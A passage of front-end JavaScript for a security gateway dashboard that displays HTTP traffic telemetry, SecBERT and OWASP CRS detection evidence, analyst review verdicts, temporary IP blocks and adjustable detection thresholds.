  const cards = [
    ['Total Ingress', d.totals.requests, 'Observed HTTP traffic', ICONS.overview, '', d.mode.toUpperCase()],
    ['Suspicious Signals', d.totals.alerts, 'SecBERT or CRS triggers', ICONS.alert, 'amber', alertRate],
    ['Perimeter Blocked', d.totals.blocked, 'Rejected with HTTP 403', ICONS.blocks, 'red', blockRate],
    ['Awaiting Review', d.totals.pending, 'Unverified threat alerts', ICONS.review, 'mint', pendingNote]
  ];

  const maximum = Math.max(1, ...d.categories.map(item => item.count));
  const categoryRows = d.categories.map(item =>
    '<button type="button" class="category" data-click="filter-label" data-label="' + escape(item.label) + '">' +
    '<div class="category-row"><strong>' + escape(titleCase(item.label)) + '</strong>' +
    '<span class="category-count">' + fmt(item.count) + '</span></div>' +
    svgProgressBar(item.count / maximum, 'warn') + '</button>'
  ).join('');

  return (controls ? head('Security Command Overview',
    '<div id="gateway-mode" data-mode="' + escape(d.mode) + '">' + gatewayModeControl(d) + '</div>' +
    periodSegmented()) : '') +
    '<div class="status-rail">' +
    '<span class="posture-pill ' + posture[1] + '">' + posture[0] + '</span>' +
    (d.cleared_at ? '<span class="rail-chip">Log reset <b>' + escape(date(d.cleared_at)) + '</b></span>' : '') +
    '<span class="rail-chip">Unscored <b>' + fmt(d.totals.unresolved) + '</b></span>' +
    '<span class="rail-chip">Avg Latency <b>' + (average === null ? '—' : Math.round(average) + ' ms') + '</b></span>' +
    '<span class="rail-chip">Active IP Blocks <b>' + fmt(d.active_blocks) + '</b></span>' +
    '</div>' +
    '<div class="metrics">' +
    cards.map(([label, count, desc, icon, color, ratio]) => '<article class="metric ' + color + '">' +
      '<div class="metric-top"><span class="metric-label">' + label + '</span><span class="metric-icon">' + icon + '</span></div>' +
      '<strong>' + fmt(count) + '</strong>' +
      '<div class="metric-foot"><span>' + desc + '</span><span class="metric-ratio">' + escape(ratio) + '</span></div>' +
      '</article>').join('') +
    '</div>' +
    '<div class="analytics"><section class="panel chart-panel"><div class="panel-head"><div>' +
    '<h2>Ingress &amp; Threat Telemetry</h2><p>Dual-spline HTTP request volume vs. SecBERT suspicious detections</p></div>' +
    '<div class="legend"><span>Ingress Requests</span><span>Suspicious Signals</span></div></div>' +
    '<p class="chart-tooltip" id="chart-tip">Hover across the telemetry scope to inspect a time bucket.</p>' +
    '<canvas id="traffic" role="img" aria-label="Time-series chart of requests and suspicious events"></canvas></section>' +
    '<section class="panel category-panel"><div class="panel-head"><div><h2>Threat Vector Distribution</h2>' +
    '<p>Click any triggered CAPEC / attack class to filter packet logs</p></div></div>' +
    postureDonut(d.totals) +
    (categoryRows || empty('No attack vectors triggered in this horizon.')) + '</section></div>' +
    '<section class="panel"><div class="panel-head"><div><h2>Live Triage Stream</h2>' +
    '<p>Most recent HTTP transactions evaluated by the gateway</p></div><a class="button" href="#requests">Full Packet Log ↗</a></div>' +
    eventsTable(d.recent) + '</section>';
}

function mountChart(points) {
  const canvas = document.querySelector('#traffic');
  if (!canvas || !points.length) return;
  const tip = document.querySelector('#chart-tip');
  const style = getComputedStyle(canvas);
  const requestColor = style.getPropertyValue('--chart-requests').trim() || '#1d4ed8';
  const alertColor = style.getPropertyValue('--chart-alerts').trim() || '#a16207';
  const gridColor = style.getPropertyValue('--chart-grid').trim() || '#dae3f0';
  const axisColor = style.getPropertyValue('--chart-axis').trim() || '#475569';
  let cursor = null;

  function smoothTrace(ctx, coords) {
    if (!coords.length) return;
    ctx.moveTo(coords[0][0], coords[0][1]);
    for (let i = 0; i < coords.length - 1; i++) {
      const [x0, y0] = coords[i];
      const [x1, y1] = coords[i + 1];
      const cpx = (x0 + x1) / 2;
      ctx.bezierCurveTo(cpx, y0, cpx, y1, x1, y1);
    }
  }

  function draw() {
    const width = canvas.clientWidth;
    const height = canvas.clientHeight;
    if (width < 80) return;
    const scale = window.devicePixelRatio || 1;
    canvas.width = Math.floor(width * scale);
    canvas.height = Math.floor(height * scale);
    const ctx = canvas.getContext('2d');
    ctx.setTransform(scale, 0, 0, scale, 0, 0);

    const left = 42;
    const right = width - 18;
    const top = 14;
    const bottom = height - 30;
    const max = Math.max(4, ...points.map(point => point.requests));
    const step = Math.ceil(max / 4);
    const limit = step * 4;
    const x = i => left + (right - left) * i / Math.max(1, points.length - 1);
    const y = count => bottom - (bottom - top) * count / limit;

    ctx.font = '11px Consolas, monospace';
    for (let i = 0; i <= 4; i++) {
      const py = y(i * step);
      ctx.beginPath();
      ctx.strokeStyle = gridColor;
      ctx.setLineDash(i === 0 ? [] : [3, 4]);
      ctx.moveTo(left, py);
      ctx.lineTo(right, py);
      ctx.stroke();
      ctx.setLineDash([]);
      ctx.fillStyle = axisColor;
      ctx.fillText(String(i * step), 6, py + 4);
    }

    const tickFormat = filters.period === '7d' ? dayFormat : timeFormat;
    for (const i of [0, Math.floor((points.length - 1) / 2), points.length - 1]) {
      const text = tickFormat.format(new Date(points[i].time));
      const px = Math.min(width - ctx.measureText(text).width - 4, Math.max(left, x(i) - ctx.measureText(text).width / 2));
      ctx.fillStyle = axisColor;
      ctx.fillText(text, px, height - 7);
    }

    const reqCoords = points.map((p, i) => [x(i), y(p.requests)]);
    const altCoords = points.map((p, i) => [x(i), y(p.alerts)]);

    const series = [
      [reqCoords, requestColor, []],
      [altCoords, alertColor, [5, 4]]
    ];
    for (const [coords, color] of series) {
      const fill = ctx.createLinearGradient(0, top, 0, bottom);
      fill.addColorStop(0, color);
      fill.addColorStop(1, 'transparent');
      ctx.save();
      ctx.globalAlpha = 0.15;
      ctx.beginPath();
      smoothTrace(ctx, coords);
      ctx.lineTo(coords[coords.length - 1][0], bottom);
      ctx.lineTo(left, bottom);
      ctx.closePath();
      ctx.fillStyle = fill;
      ctx.fill();
      ctx.restore();
    }
    for (const [coords, color, dash] of series) {
      ctx.save();
      ctx.beginPath();
      smoothTrace(ctx, coords);
      ctx.strokeStyle = color;
      ctx.lineWidth = 2.2;
      ctx.setLineDash(dash);
      ctx.stroke();
      ctx.restore();
    }

    /* Highlight Non-Zero Alert Peaks */
    points.forEach((p, i) => {
      if (p.alerts > 0) {
        ctx.beginPath();
        ctx.arc(altCoords[i][0], altCoords[i][1], 3, 0, Math.PI * 2);
        ctx.fillStyle = alertColor;
        ctx.fill();
      }
    });

    /* Hover indicator */
    if (cursor !== null) {
      const i = Math.max(0, Math.min(points.length - 1, Math.round((cursor - left) /
        Math.max(1, right - left) * (points.length - 1))));
      const point = points[i];
      const cx = x(i);
      ctx.beginPath();
      ctx.strokeStyle = axisColor;
      ctx.setLineDash([3, 3]);
      ctx.moveTo(cx, top);
      ctx.lineTo(cx, bottom);
      ctx.stroke();
      ctx.setLineDash([]);

      for (const [py, col] of [[y(point.requests), requestColor], [y(point.alerts), alertColor]]) {
        ctx.beginPath();
        ctx.arc(cx, py, 4.5, 0, Math.PI * 2);
        ctx.fillStyle = '#ffffff';
        ctx.fill();
        ctx.lineWidth = 2;
        ctx.strokeStyle = col;
        ctx.stroke();
      }

      const pct = point.requests ? ((point.alerts / point.requests) * 100).toFixed(1) + '% flagged' : '0% flagged';
      tip.textContent = date(point.time) + '  //  ' + point.requests + ' ingress · ' + point.alerts + ' suspicious (' + pct + ')';
    }
  }

  canvas.onpointermove = event => { cursor = event.offsetX; draw(); };
  canvas.onpointerleave = () => {
    cursor = null;
    tip.textContent = 'Hover across the telemetry scope to inspect a time bucket.';
    draw();
  };
  drawTraffic = draw;
  draw();
}

function requestScreens(d) {
  const hasFilters = Boolean(filters.q || filters.ip || filters.label || filters.review || filters.traffic !== 'triage');
  const filtersHtml = '<form id="filters" class="filters">' +
    '<label>Target / Method<input name="q" placeholder="/api/login or POST" value="' + escape(filters.q) + '"></label>' +
    '<label>Source IP<input name="ip" placeholder="IPv4 or IPv6" value="' + escape(filters.ip) + '"></label>' +
    periodSelect() +
    select('label', 'Attack Vector', [['', 'All vectors'], ...d.labels.map(label => [label, titleCase(label)])], filters.label) +
    select('review', 'Verdict', [['', 'All verdicts'], ['pending', 'Awaiting triage'], ...Object.entries(labels)], filters.review) +
    select('traffic', 'Stream Lens', [['triage', 'Triage (hide noise)'], ['socketio', 'Socket.IO'], ['all', 'All raw traffic']], filters.traffic) +
    '<button class="primary" type="submit">Filter</button>' +
    (hasFilters ? '<button type="button" data-click="reset-filters">Reset</button>' : '') +
    '</form>';
  return head('HTTP Packet Stream',
    '<div class="mode"><i></i> Auto-sync · 5s</div>') +
    '<section class="panel">' + filtersHtml + '<div id="request-results">' + listContent(d) + '</div></section>';
}

function pagination(d, section) {
  return '<nav class="pagination" aria-label="Pagination"><span>PAGE ' + d.page + ' OF ' + d.pages + '</span><div>' +
    '<button type="button" data-click="' + section + '-page" data-page="' + (d.page - 1) + '"' +
    (d.page <= 1 ? ' disabled' : '') + '>← Prev</button>' +
    '<button type="button" data-click="' + section + '-page" data-page="' + (d.page + 1) + '"' +
    (d.page >= d.pages ? ' disabled' : '') + '>Next →</button></div></nav>';
}

function listContent(d) {
  const history = d.history ? '<button type="button" data-click="request-log-live">Live log</button>' :
    d.cleared_at ? '<button type="button" data-click="request-log-history">View history</button>' : '';
  const clear = isAdmin() && !d.history && !simMode ?
    '<button type="button" class="clear-log" data-click="clear-request-log">Clear request log</button>' : '';
  const scope = d.history ? ' · History' : d.cleared_at ? ' · Since ' + date(d.cleared_at) : '';
  const hidden = d.hidden_socket_io ? '<p>' + fmt(d.hidden_socket_io) +
    ' Socket.IO requests hidden in Triage</p>' : '';
  const results = !d.count && (d.history || d.hidden_socket_io) ?
    empty('No requests match this view.') : eventsTable(d.results);
  return '<div class="panel-head"><div><h2>Request log</h2><p>' + fmt(d.count) +
    ' matching requests' + escape(scope) + '</p>' + hidden + '</div><div class="log-actions">' +
    history + clear + '</div></div>' + pagination(d, 'requests') + results;
}

function requestContent(e, c) {
  const heading = '<div class="panel-head"><div><h2>Request content</h2><p>Reconstructed by the gateway. Sensitive fields are masked. Retained for 7 days.</p></div></div>';
  if (!c) return '<section class="panel">' + heading +
    empty('No saved preview. Content was not captured or its 7-day retention period has ended.') + '</section>';
  const block = value => '<pre>' + escape(value) + '</pre>';
  const pairs = encoded => Array.from(new URLSearchParams(encoded),
    ([name, value]) => name + ' = ' + value).join('\n');
  const query = c.target.includes('?') ? c.target.slice(c.target.indexOf('?') + 1) : '';
  const headers = c.headers.map(([name, value]) => name + ': ' + value).join('\n');
  const note = {
    empty: 'No request body',
    withheld: 'Sensitive text withheld',
    unsupported: 'No text preview for this content type',
    invalid: 'Content could not be parsed safely'
  };
  let parsed = note[c.kind] || c.body;
  if (c.kind === 'json' && !c.body_cut) {
    try { parsed = JSON.stringify(JSON.parse(c.body), null, 2); } catch { parsed = c.body; }
  }
  if (c.kind === 'form') parsed = pairs(c.body);
  const line = e.method + ' ' + c.target + ' ' + c.version;
  const httpBody = c.kind === 'empty' ? '' : note[c.kind] ? '[' + note[c.kind] + ']' : c.body;
  const reconstructed = line + '\r\n' + headers + '\r\n\r\n' + httpBody;
  return '<section class="panel preview">' + heading +
    '<div class="preview-controls" role="group" aria-label="Request view">' +
    '<button type="button" data-click="preview-parsed" aria-pressed="true">Parsed view</button>' +
    '<button type="button" data-click="preview-http" aria-pressed="false">HTTP view</button>' +
    '<button type="button" data-click="copy-preview">Copy HTTP</button></div>' +
    (c.body_cut || c.target_cut ? '<p class="panel-note">Preview truncated at 32 KiB.</p>' : '') +
    (c.kind === 'multipart' ? '<p class="panel-note">Upload summary only. File contents omitted.</p>' : '') +
    '<div class="preview-data" id="preview-parsed"><h3>Request line</h3>' + block(line) +
    '<h3>Query parameters</h3>' + block(query ? pairs(query) : 'No query parameters') +
    '<details><summary>Request headers (' + c.headers.length + ')</summary>' + block(headers) + '</details>' +
    '<h3>Request body · ' + fmt(e.body_bytes) + ' bytes</h3>' + block(parsed) + '</div>' +
    '<div class="preview-data" id="preview-http" hidden>' + block(reconstructed) + '</div></section>';
}

function confidenceMeter(probability, threshold, active) {
  const fillW = Math.max(2, Math.min(200, Math.round(probability * 200)));
  const threshX = Math.max(2, Math.min(198, Math.round(threshold * 200)));
  return '<svg class="conf-svg" viewBox="0 0 200 8" preserveAspectRatio="none" aria-hidden="true">' +
    '<rect x="0" y="1" width="200" height="6" rx="3" class="bar-track"></rect>' +
    '<rect x="0" y="1" width="' + fillW + '" height="6" rx="3" class="bar-fill' + (active ? ' danger' : '') + '"></rect>' +
    '<line x1="' + threshX + '" y1="0" x2="' + threshX + '" y2="8" class="bar-threshold"></line></svg>';
}

function details(d) {
  const e = d.event;
  const m = d.evidence.model || {};
  const rule = d.evidence.crs || {};
  const pct = score => (score * 100).toFixed(1) + '%';

  const scores = m.scores?.length ? '<div class="table-wrap"><table><thead><tr>' +
    '<th>Attack Vector</th><th>Confidence vs. Threshold</th><th>Score / Limit</th><th>Decision</th></tr></thead><tbody>' +
    m.scores.map(s => '<tr><td><strong>' + escape(titleCase(s.label)) + '</strong></td>' +
      '<td class="conf-cell">' + confidenceMeter(s.probability, s.threshold, s.active) + '</td>' +
      '<td class="mono">' + pct(s.probability) + ' <small>/ ' + pct(s.threshold) + '</small></td>' +
      '<td>' + (s.active ? badge('Triggered', 'danger') : badge('Nominal', 'ok')) + '</td></tr>').join('') +
    '</tbody></table></div>' :
    empty(m.error ? titleCase(m.error) : 'No SecBERT probability scores recorded for this packet.');

  const rules = rule.hits?.length ? '<ul class="evidence-list">' +
    rule.hits.map(hit => '<li>' + badge('CRS ' + hit.rule_id, 'warning') + ' <strong>' + escape(hit.name) +
      '</strong><small>Matched variable: ' + escape(hit.field) + '</small></li>').join('') + '</ul>' :
    empty(rule.status === 'complete' ? 'Zero OWASP CRS rule violations triggered.' : 'OWASP CRS engine not configured for this transaction.');

  const sortedConcepts = m.concepts?.scores?.length
    ? [...m.concepts.scores].sort((a, b) => (b.score - b.threshold) - (a.score - a.threshold))
    : [];
  const concepts = sortedConcepts.length ? '<h3>Concept probe responses</h3><ul class="evidence-list">' +
    sortedConcepts.map(score => {
      const triggered = score.active ?? (score.score >= score.threshold);
      const norm = 1 / (1 + Math.exp(-(score.score - score.threshold)));
      return '<li><div class="category-row"><strong>' + escape(titleCase(score.name)) +
        '</strong><span class="mono">' + score.score.toFixed(3) + ' <small>(thr ' + score.threshold.toFixed(3) + ')</small> ' +
        (triggered ? badge('Active', 'warning') : '') + '</span></div>' +
        svgProgressBar(norm, triggered ? 'warn' : '') + '</li>';
    }).join('') + '</ul>' : '';

  const agreement = m.status === 'complete' && rule.status === 'complete' ?
    badge(m.would_block === rule.would_block ? 'SecBERT & CRS Agree' : 'SecBERT & CRS Diverge', m.would_block === rule.would_block ? 'info' : 'warning') : '';

  const stats = [
    ['Request ID', e.id],
    ['Received (UTC)', new Date(e.received).toISOString()],
    ['Source IP', e.ip || 'Unknown'],
    ['HTTP Status', e.http ? 'HTTP ' + e.http : 'Pending'],
    ['Gateway Latency', e.ms == null ? '—' : e.ms + ' ms'],
    ['Payload Size', fmt(e.body_bytes) + ' bytes'],
    ['Gateway Policy', titleCase(e.gateway_mode)],
    ['Decision Reason', titleCase(e.reason)]
  ];

  const topActions = '<button type="button" data-click="copy-id" data-id="' + escape(e.id) + '">Copy ID</button>' +
    (isAdmin() && e.ip ? '<button type="button" class="danger-btn" data-click="block-event">Temporarily block IP</button>' : '');

  const verdictChoices = Object.entries(labels).filter(([id]) => id !== 'false_positive' || e.flagged);
  const chosenVerdict = e.verdict || verdictChoices[0][0];
  const actions = e.action !== 'processing' && e.detection !== 'pending' ?
    '<form id="review-form" class="form-stack">' +
    '<div class="verdict-grid" role="radiogroup" aria-label="Analyst verdict">' +
    verdictChoices.map(([val, text]) => '<label class="verdict-card"><input type="radio" name="verdict" value="' +
      escape(val) + '"' + (chosenVerdict === val ? ' checked' : '') + '><span>' + escape(text) + '</span></label>').join('') +
    '</div>' +
    '<label>Analyst notes<textarea name="notes" maxlength="1000" rows="3" placeholder="What did you observe?"></textarea></label>' +
    '<button class="primary" type="submit">Save review</button></form>' :
    empty('Review becomes available after processing.');

  const history = d.reviews.length ? '<ul class="evidence-list history">' + d.reviews.map(r =>
    '<li>' + badge(labels[r.verdict], r.verdict === 'confirmed_attack' ? 'danger' : r.verdict === 'benign' ? 'ok' : 'info') +
    '<small>' + escape(r.analyst__username) + ' · ' + escape(date(r.created_at)) + '</small>' +
    (r.notes ? '<p>' + escape(r.notes) + '</p>' : '') + '</li>').join('') +
    '</ul>' : empty('No reviews yet.');

  return '<a class="back" href="#requests">← All requests</a>' +
    head(escape(e.method) + ' ' + escape(e.path), topActions) +
    '<div class="status-rail">' + methodChip(e.method) + statusBadge(e) + actionBadge(e) + agreement +
    '<span class="rail-chip">IP <b>' + escape(e.ip || 'Unknown') + '</b></span></div>' +
    '<div class="detail-grid"><div class="stack">' + requestContent(e, d.request_content) +
    '<section class="panel"><div class="panel-head"><div><h2>SecBERT analysis</h2><p>Multi-label probability scores vs. calibrated decision thresholds (dashed line)</p></div></div>' +
    scores + concepts +
    '</section><section class="panel"><div class="panel-head"><div><h2>CRS evidence</h2><p>Independent signature rule evaluation</p></div></div>' + rules + '</section>' +
    '<section class="panel"><div class="panel-head"><h2>Request information</h2></div><dl>' +
    stats.map(([name, value]) => '<dt>' + name + '</dt><dd>' + escape(value) + '</dd>').join('') +
    '</dl></section></div>' +
    '<div class="stack"><section class="panel form-panel"><div class="panel-head"><div><h2>Human review</h2><p>Record ground-truth review verdict</p></div></div>' +
    actions + '</section><section class="panel"><div class="panel-head"><h2>Review history</h2></div>' +
    history + '</section></div></div>';
}

function blocksScreen(d) {
  const presets = [['10', '10m'], ['60', '1h'], ['360', '6h'], ['1440', '24h']];
  const form = isAdmin() ? '<section class="panel form-panel"><div class="panel-head"><div><h2>Temporary block</h2>' +
    '<p>Applies immediately to new requests through the gateway.</p></div></div><form id="block-form" class="form-stack">' +
    '<label>Source IP<input name="ip" placeholder="127.0.0.1" required maxlength="45" value="' + escape(blockDraft?.ip || '') + '"></label>' +
    '<label>Reason<input name="reason" required maxlength="240" placeholder="Describe the review finding"></label>' +
    '<label>Duration (minutes)<input type="number" id="block-minutes" name="minutes" value="10" min="1" max="1440" required></label>' +
    '<div class="preset-pills">' + presets.map(([mins, label]) =>
      '<button type="button" data-click="duration-preset" data-minutes="' + mins + '">' + label + '</button>').join('') + '</div>' +
    (blockDraft ? '<small class="mono">Linked request ' + escape(blockDraft.id) + '</small>' : '') +
    '<button class="primary" type="submit">Block IP</button></form></section>' : '';
  return head('IP Management',
    '<span id="active-block-count">' + badge(d.active + ' active', d.active ? 'danger' : 'ok') + '</span>') +
    '<div class="' + (isAdmin() ? 'detail-grid' : 'stack') + '"><section class="panel"><div class="panel-head"><div><h2>Block history</h2><p>Active, expired, and revoked source IP restrictions</p></div></div>' +
    '<div id="block-history">' + blockHistory(d) + '</div></section>' + form + '</div>';
}

function blockHistory(d) {
  return d.results.length ? '<div class="table-wrap"><table><thead><tr><th>IP / reason</th><th>State</th><th>Expires / by</th><th>Action</th>' +
    '</tr></thead><tbody>' + d.results.map(b => '<tr><td><code>' + escape(b.ip) + '</code><small>' + escape(b.reason) + '</small></td>' +
      '<td>' + badge(titleCase(b.status), b.status === 'active' ? 'danger' : 'muted') + '</td><td class="mono">' + escape(date(b.expires)) +
      '<small>' + escape(b.by) + '</small></td><td>' + (isAdmin() && b.status === 'active' ?
        '<button type="button" data-click="revoke" data-id="' + b.id + '">Unblock</button>' : '<span class="mono">—</span>') + '</td></tr>').join('') +
      '</tbody></table></div>' + pagination(d, 'blocks') : empty('No temporary blocks recorded.', true);
}

function thresholdRows(thresholds) {
  return thresholds.map(({label, percent}) => {
    const name = escape(titleCase(label));
    const current = thresholdPercent.format(percent) + '%';
    const draft = Math.round(percent / 5) * 5;
    return '<li class="threshold-row"><strong>' + name + '</strong>' +
      '<button type="button" class="threshold-value" data-click="edit-threshold" aria-label="Edit ' +
      name + ' threshold (' + current + ')">' + current + '</button>' +
      '<form class="threshold-editor" data-label="' + escape(label) + '" hidden>' +
      '<input type="range" name="percent" min="0" max="100" step="5" value="' + draft + '" aria-label="' +
      name + ' threshold" aria-valuetext="' + draft + '%">' +
      '<output class="mono" aria-hidden="true">' + draft + '%</output>' +
      '<button class="primary" type="submit">Save</button>' +
      '<button type="button" data-click="cancel-threshold">Cancel</button></form></li>';
  }).join('');
}

function thresholdsScreen(d) {
  return head('SecBERT Thresholds', simMode ? badge('Live settings', 'info') : '') +
    '<section class="panel threshold-panel" aria-label="Attack thresholds">' +
    '<ul class="threshold-list">' + thresholdRows(d.thresholds) + '</ul></section>';
}

function showThresholdDraft(slider) {
  const draft = slider.value + '%';
  slider.setAttribute('aria-valuetext', draft);
  slider.form.querySelector('output').value = draft;
}

function setThresholdEditor(form, editing) {
  const button = form.closest('.threshold-row').querySelector('.threshold-value');
  form.hidden = !editing;
  button.hidden = editing;
  if (editing) {
    form.reset();
    showThresholdDraft(form.elements.percent);
    form.elements.percent.focus();
  } else {
    button.focus();
  }
}

async function saveThreshold(form) {
  const slider = form.elements.percent;
  if (!isAdmin() || slider.disabled) return;
  const label = form.dataset.label;
  const percent = slider.valueAsNumber;
  const controls = Array.from(form.elements);
  controls.forEach(control => { control.disabled = true; });
  try {
    const d = await api('thresholds', {label, percent});
    if (!form.isConnected) return;
    const list = form.closest('.threshold-list');
    list.innerHTML = thresholdRows(d.thresholds);
    list.querySelector('.threshold-editor[data-label="' + CSS.escape(label) + '"]')
      ?.closest('.threshold-row').querySelector('.threshold-value').focus();
    notify(titleCase(label) + ' threshold saved for new requests.');
  } catch (error) {
    if (form.isConnected) notify(error.message, true);
  } finally {
    controls.forEach(control => { control.disabled = false; });
    if (form.isConnected) slider.focus();
  }
}

function currentRequest() {
  return 'events?' + new URLSearchParams(filters);
}

async function render() {
  const token = ++viewToken;
  drawTraffic = null;
  detailPending = false;
  if (!account) {
    app.innerHTML = loginScreen();
    mountLoginCanvas();
    return;
  }
  cancelAnimationFrame(neuralFrame);
  const [section, id] = nav();
  app.innerHTML = shell(section);
  const screen = document.querySelector('#screen');
  try {
    let html;
    let chart;
    if (section === 'requests' && id) {
      const d = await api('events/' + encodeURIComponent(id));
      activeDetail = d.event;
      detailPending = d.event.action === 'processing' || d.event.detection === 'pending';
      html = details(d);
    } else if (section === 'requests') {
      html = requestScreens(await api(currentRequest()));
    } else if (section === 'blocks') {
      html = blocksScreen(await api('blocks?page=' + blockPage));
    } else if (section === 'thresholds') {
      html = isAdmin() ? thresholdsScreen(await api('thresholds')) :
        empty('Only administrators can edit SecBERT thresholds.');
    } else {
      const d = await api('overview?period=' + filters.period);
      html = overviewScreen(d);
      chart = d.timeline;
    }
    if (token !== viewToken) return;
    if (chart) {
      const split = html.indexOf('<div class="status-rail">');
      html = html.slice(0, split) + '<div id="overview-results">' + html.slice(split) + '</div>';
    }
    screen.innerHTML = html;
    if (chart) mountChart(chart);
  } catch (error) {
    if (token === viewToken) screen.innerHTML = empty(error.message);
  } finally {
    screen.setAttribute('aria-busy', 'false');
  }
}

document.addEventListener('submit', async event => {
  const form = event.target;
  if (form.classList.contains('threshold-editor')) {
    event.preventDefault();
    await saveThreshold(form);
    return;
  }
  if (!['login-form', 'filters', 'review-form', 'block-form'].includes(form.id)) return;
  event.preventDefault();
  const values = Object.fromEntries(new FormData(form));
  if (form.id === 'filters') {
    Object.assign(filters, values, {page: 1});
    render();
    return;
  }
  const button = form.querySelector('button[type=submit]');
  button.disabled = true;
  try {
    if (form.id === 'login-form') {
      const result = await api('login', values);
      account = result.account;
    } else if (form.id === 'review-form') {
      await api('events/' + nav()[1] + '/reviews', values);
      notify('Analyst verdict saved to audit trail.');
    } else {
      await api('blocks', {
        ...values,
        minutes: Number(values.minutes),
        request_id: blockDraft?.ip === values.ip.trim() ? blockDraft.id : ''
      });
      blockDraft = null;
      blockPage = 1;
      notify('Perimeter IP quarantine deployed.');
    }
    render();
  } catch (error) {
    if (form.id === 'login-form') {
      const feedback = document.querySelector('#login-error');
      if (feedback) feedback.textContent = error.message;
    } else {
      notify(error.message, true);
    }
  } finally {
    button.disabled = false;
  }
});

document.addEventListener('input', event => {
  if (event.target.matches('.threshold-editor input')) showThresholdDraft(event.target);
});

document.addEventListener('keydown', event => {
  if (event.key === 'Enter' && event.target.matches('.threshold-editor input')) {
    event.preventDefault();
    event.target.form.requestSubmit();
  }
});

document.addEventListener('click', async event => {
  const button = event.target.closest('[data-click]');
  if (!button) return;
  const {click, page, id, mode, period, label, minutes} = button.dataset;
  try {
    if (click === 'edit-threshold') {
      const list = button.closest('.threshold-list');
      const active = list.querySelector('.threshold-editor:not([hidden])');
      if (active?.elements.percent.disabled) return;
      if (active) setThresholdEditor(active, false);
      setThresholdEditor(button.closest('.threshold-row').querySelector('.threshold-editor'), true);
      return;
    }
    if (click === 'cancel-threshold') {
      setThresholdEditor(button.form, false);
      return;
    }
    if (click === 'toggle-sim') {
      simMode = !simMode;
      notify(simMode ? 'Simulation Telemetry enabled (local database unchanged).' : 'Switched back to Live Backend Stream.');
      if (simMode && nav()[0] === 'requests' && nav()[1] && !String(nav()[1]).startsWith('sim-')) {
        location.hash = 'requests';
        return;
      }
      if (!simMode && nav()[0] === 'requests' && String(nav()[1] || '').startsWith('sim-')) {
        location.hash = 'requests';
        return;
      }
      render();
      return;
    }
    if (click === 'set-period' && period) {
      filters.period = period;
      filters.page = 1;
      render();
      return;
    }
    if (click === 'set-mode' && mode) {
      const container = document.querySelector('#gateway-mode');
      const current = container?.dataset.mode || 'observe';
      if (mode === current) return;
      if (mode === 'enforce' && !simMode && !window.confirm(
        'Enable Enforce? A SecBERT attack detection blocks the request and its source IP for 10 minutes. Admins can unblock it in IP Perimeter.'
      )) return;
      button.disabled = true;
      try {
        const result = await api('gateway-mode', {mode});
        notify('Gateway policy switched to ' + titleCase(result.mode) + '.');
        render();
      } finally {
        button.disabled = false;
      }
      return;
    }
    if (click === 'filter-label' && label) {
      filters.label = label;
      filters.page = 1;
      location.hash = 'requests';
      return;
    }
    if (click === 'reset-filters') {
      Object.assign(filters, {q: '', ip: '', label: '', review: '', traffic: 'triage', page: 1});
      render();
      return;
    }
    if (click === 'duration-preset' && minutes) {
      const input = document.querySelector('#block-minutes');
      if (input) input.value = minutes;
      return;
    }
    if (click === 'copy-id' && id) {
      await navigator.clipboard.writeText(id);
      notify('Request ID copied to clipboard.');
      return;
    }
    if (click === 'preview-http' || click === 'preview-parsed') {
      for (const paneId of ['preview-http', 'preview-parsed']) {
        document.getElementById(paneId).hidden = paneId !== click;
        document.querySelector('[data-click="' + paneId + '"]').setAttribute('aria-pressed', String(paneId === click));
      }
      return;
    }
    if (click === 'copy-preview') {
      await navigator.clipboard.writeText(document.querySelector('#preview-http pre').textContent);
      notify('Redacted HTTP stream copied.');
      return;
    }
    if (click === 'logout') {
      await api('logout', {});
      account = null;
      simMode = false;
    } else if (click === 'requests-page') {
      filters.page = Number(page);
    } else if (click === 'request-log-history' || click === 'request-log-live') {
      filters.scope = click === 'request-log-history' ? 'history' : 'live';
      filters.page = 1;
    } else if (click === 'clear-request-log') {
      if (button.disabled || !window.confirm(
        'Clear the live log and restart Overview request counts for all users? Previous requests and reviews remain available in View Archived History.'
      )) return;
      button.disabled = true;
      try {
        await api('events/clear', {});
        Object.assign(filters, {scope: 'live', page: 1, q: '', ip: '', label: '', review: ''});
        notify('Live packet log cleared.');
      } finally {
        button.disabled = false;
      }
    } else if (click === 'blocks-page') {
      blockPage = Number(page);
    } else if (click === 'block-event') {
      blockDraft = {ip: activeDetail.ip, id: activeDetail.id};
      location.hash = 'blocks';
      return;
    } else if (click === 'revoke') {
      await api('blocks/' + id + '/revoke', {});
      notify('IP quarantine revoked.');
    }
    render();
  } catch (error) {
    notify(error.message, true);
  }
});

window.addEventListener('hashchange', render);
window.addEventListener('resize', () => drawTraffic?.());

setInterval(async () => {
  if (!account || simMode || document.hidden || waiting) return;
  const token = viewToken;
  const [section, id] = nav();
  waiting = true;
  try {
    if (section === 'requests' && !id) {
      const target = document.querySelector('#request-results');
      if (!target || target.contains(document.activeElement)) return;
      const d = await api(currentRequest());
      if (token === viewToken) target.innerHTML = listContent(d);
    }
    if (section === 'requests' && id && detailPending) await render();
    if (section === 'blocks') {
      const target = document.querySelector('#block-history');
      if (!target || target.contains(document.activeElement)) return;
      const d = await api('blocks?page=' + blockPage);
      if (token === viewToken) {
        target.innerHTML = blockHistory(d);
        document.querySelector('#active-block-count').innerHTML = badge(d.active + ' active', d.active ? 'danger' : 'ok');
      }
    }
    if (section === 'overview' && document.querySelector('#overview-results')) {
      const target = document.querySelector('#overview-results');
      if (target.contains(document.activeElement) || target.querySelector('canvas:hover')) return;
      const d = await api('overview?period=' + filters.period);
      if (token === viewToken) {
        const mode = document.querySelector('#gateway-mode');
        if (mode && mode.dataset.mode !== d.mode &&
            !mode.contains(document.activeElement) && !mode.querySelector('button:disabled')) {
          mode.innerHTML = gatewayModeControl(d);
          mode.dataset.mode = d.mode;
        }
        target.innerHTML = overviewScreen(d, false);
        mountChart(d.timeline);
      }
    }
  } catch (error) {
    if (account) notify(error.message, true);
  } finally {
    waiting = false;
  }
}, 5000);

api('session').then(result => {
  account = result.account;
  render();
}).catch(error => { app.innerHTML = empty(error.message); });
